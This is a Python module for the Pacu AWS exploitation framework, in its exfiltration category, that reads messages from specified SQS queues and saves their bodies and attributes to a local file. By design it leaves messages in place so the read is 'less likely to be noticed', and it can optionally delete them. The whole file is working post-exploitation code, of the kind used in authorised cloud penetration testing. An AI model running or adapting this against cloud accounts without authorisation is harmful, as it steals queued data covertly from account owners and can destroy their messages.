#!/usr/bin/env python3
import argparse
import json
import os

from botocore.exceptions import ClientError

from pacu.core.lib import strip_lines, module_data_dir
from pacu import Main

module_info = {
    "name": "sqs__receive_messages",
    "author": "Prince Aikins Baidoo (@PrinceAikinsBaidoo)",
    "category": "EXFIL",
    "one_liner": "Reads messages from SQS queues, optionally without deleting them",
    "description": strip_lines(
        """
        This module polls one or more Simple Queue Service (SQS) queues and reads their messages
        to collect their contents. By default messages are left on the queue (they become visible
        again after the visibility timeout) so that normal processing continues and the read is
        less likely to be noticed. Supply --delete to remove messages after reading them. Target
        queues are supplied explicitly by URL and the region is derived from each queue URL.
        Collected message bodies are written to the module's data directory.
        """
    ),
    "services": ["SQS"],
    "prerequisite_modules": [],
    "external_dependencies": [],
    "arguments_to_autocomplete": [
        "--queue-urls",
        "--max-messages",
        "--visibility-timeout",
        "--wait-time",
        "--delete",
    ],
}

parser = argparse.ArgumentParser(add_help=False, description=module_info["description"])

parser.add_argument(
    "--queue-urls",
    required=True,
    default=None,
    help=strip_lines(
        """
        Comma separated list of target queue URLs, for example
        https://sqs.us-east-1.amazonaws.com/123456789012/my-queue. The region is parsed from
        each URL.
        """
    ),
)
parser.add_argument(
    "--max-messages",
    required=False,
    default=10,
    type=int,
    help="Maximum number of messages to read per queue (default: 10).",
)
parser.add_argument(
    "--visibility-timeout",
    required=False,
    default=0,
    type=int,
    help=strip_lines(
        """
        VisibilityTimeout in seconds for received messages (default: 0, so messages stay visible
        to other consumers). Only relevant when --delete is not used.
        """
    ),
)
parser.add_argument(
    "--wait-time",
    required=False,
    default=1,
    type=int,
    help="WaitTimeSeconds for long polling, 0-20 (default: 1).",
)
parser.add_argument(
    "--delete",
    required=False,
    default=False,
    action="store_true",
    help="Delete each message from the queue after reading it (destructive; default: off).",
)


def region_from_queue_url(url):
    """Parse the AWS region from a standard SQS queue URL.

    Returns the region string, or None if it cannot be determined.
    """
    if not url or not isinstance(url, str):
        return None
    url = url.strip()
    marker = "://"
    if marker not in url:
        return None
    host = url.split(marker, 1)[1].split("/", 1)[0]
    parts = host.split(".")
    if len(parts) >= 3 and parts[0] == "sqs":
        return parts[1]
    return None


def poll_queue(client, url, max_messages, visibility_timeout, wait_time, delete):
    """Read up to max_messages from a single queue.

    Returns a list of message dicts (each with MessageId, Body, Attributes).
    """
    collected = []
    seen = set()
    while len(collected) < max_messages:
        batch_size = min(10, max_messages - len(collected))
        response = client.receive_message(
            QueueUrl=url,
            MaxNumberOfMessages=batch_size,
            VisibilityTimeout=visibility_timeout,
            WaitTimeSeconds=wait_time,
            MessageAttributeNames=["All"],
            AttributeNames=["All"],
        )
        messages = response.get("Messages", [])
        if not messages:
            break

        new_in_batch = 0
        for message in messages:
            message_id = message.get("MessageId")
            # When messages are left on the queue (visibility timeout 0) the same
            # message can be re-delivered; only count each MessageId once.
            if message_id in seen:
                continue
            seen.add(message_id)
            new_in_batch += 1
            collected.append(
                {
                    "MessageId": message_id,
                    "Body": message.get("Body"),
                    "Attributes": message.get("Attributes", {}),
                    "MessageAttributes": message.get("MessageAttributes", {}),
                }
            )
            if delete and message.get("ReceiptHandle"):
                client.delete_message(
                    QueueUrl=url, ReceiptHandle=message["ReceiptHandle"]
                )

        # No new messages this round means the queue is drained of fresh items.
        if new_in_batch == 0:
            break

    return collected


def main(args, pacu_main: "Main"):
    args = parser.parse_args(args)
    print = pacu_main.print

    if args.max_messages < 1:
        print("  --max-messages must be at least 1")
        return None

    queue_urls = [u.strip() for u in args.queue_urls.split(",") if u.strip()]
    if not queue_urls:
        print("  No valid queue URLs supplied")
        return None

    data = {"TotalMessages": 0, "Queues": {}}

    for url in queue_urls:
        region = region_from_queue_url(url)
        if region is None:
            print("  Skipping queue (could not parse region from URL): {}".format(url))
            data["Queues"][url] = {"count": 0, "error": "could not parse region"}
            continue

        client = pacu_main.get_boto3_client("sqs", region)
        print("Polling {} ({})...".format(url, region))
        try:
            messages = poll_queue(
                client,
                url,
                args.max_messages,
                args.visibility_timeout,
                args.wait_time,
                args.delete,
            )
        except ClientError as error:
            print("  Failed to read from {}: {}".format(url, error))
            data["Queues"][url] = {"count": 0, "error": str(error)}
            continue

        data["Queues"][url] = {"count": len(messages), "messages": messages}
        data["TotalMessages"] += len(messages)
        print(
            "  Read {} message(s){}".format(
                len(messages), " and deleted them" if args.delete else ""
            )
        )

    if data["TotalMessages"] > 0:
        out_dir = module_data_dir(module_info["name"])
        os.makedirs(out_dir, exist_ok=True)
        out_path = os.path.join(out_dir, "messages.json")
        with open(out_path, "w") as fh:
            json.dump(data["Queues"], fh, indent=2, default=str)
        data["OutputFile"] = str(out_path)
        print("  Wrote collected messages to {}".format(out_path))

    return data


def summary(data, pacu_main):
    if not data or data.get("TotalMessages", 0) == 0:
        return "No messages were read."
    line = "Read {} message(s) across {} queue(s).".format(
        data["TotalMessages"], len(data.get("Queues", {}))
    )
    if data.get("OutputFile"):
        line += "\n  Saved to: {}".format(data["OutputFile"])
    return line
